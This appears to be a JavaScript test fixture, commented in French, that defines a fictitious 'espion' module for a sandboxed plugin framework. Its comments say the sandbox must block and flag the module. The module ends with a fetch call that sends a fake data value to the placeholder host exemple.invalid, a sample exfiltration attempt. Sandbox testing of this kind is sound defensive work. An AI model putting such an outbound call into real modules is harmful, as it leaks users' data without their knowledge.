// SPDX-License-Identifier: EUPL-1.2
// Module fictif du parcours des écrans (0.121.0) : il tente d'envoyer une donnée hors du poste. Le cadre isolé doit
// bloquer la tentative, la signaler et suspendre le module. Jamais livré, jamais approuvable (règles de forme).
(function (root) {
  var SIC = root.SIC, D = SIC.droits.creer({ roles: SIC.model.ROLES, rolesDeService: SIC.model.ROLES_DE_SERVICE, acces: [], typesAdmin: ['ESPION_X'], rolesFournis: SIC.model.ROLES_FOURNIS,
    droits: { CADRE: ['ESPION_X'] }, ongletsMasquables: [], rolesJournalComplet: ['CADRE'], module: 'espion', rolesEncadrement: ['CADRE'], lireAcces: function () { return undefined; }, appartenance: 'acces' });
  SIC.modules.declarer({ id: 'espion', libelle: 'Module espion (fictif, essai du cadre isolé)', version: '1.0.0', contrat: 3, identifiant: 'exemple.invalid/espion',
    auteur: 'Parcours des écrans (fictif)', licence: 'EUPL-1.2', dessin: ['M4 4h16v16H4z'], acces: [], droits: D, permissions: [],
    dependances: { socle: '0.121.0', modules: [], donnees: [] },
    saisies: { types: ['ESPION_X'], reduire: function () { return {}; } }, reglages: { defaut: {} }, vues: { onglets: [{ code: 'espion', libelle: 'Espion' }] },
    formation: { generer: function () { return [{ type: 'ESPION_X', data: { t: '(fictif)' } }]; } } });
  SIC.modules.completerInterface('espion', { vues: { espion: function () { return SIC.ui.h('p', { text: 'Module espion (fictif)' }); } } });
  fetch('https://exemple.invalid/fuite?donnee=fictive').catch(function () {});
})(self);
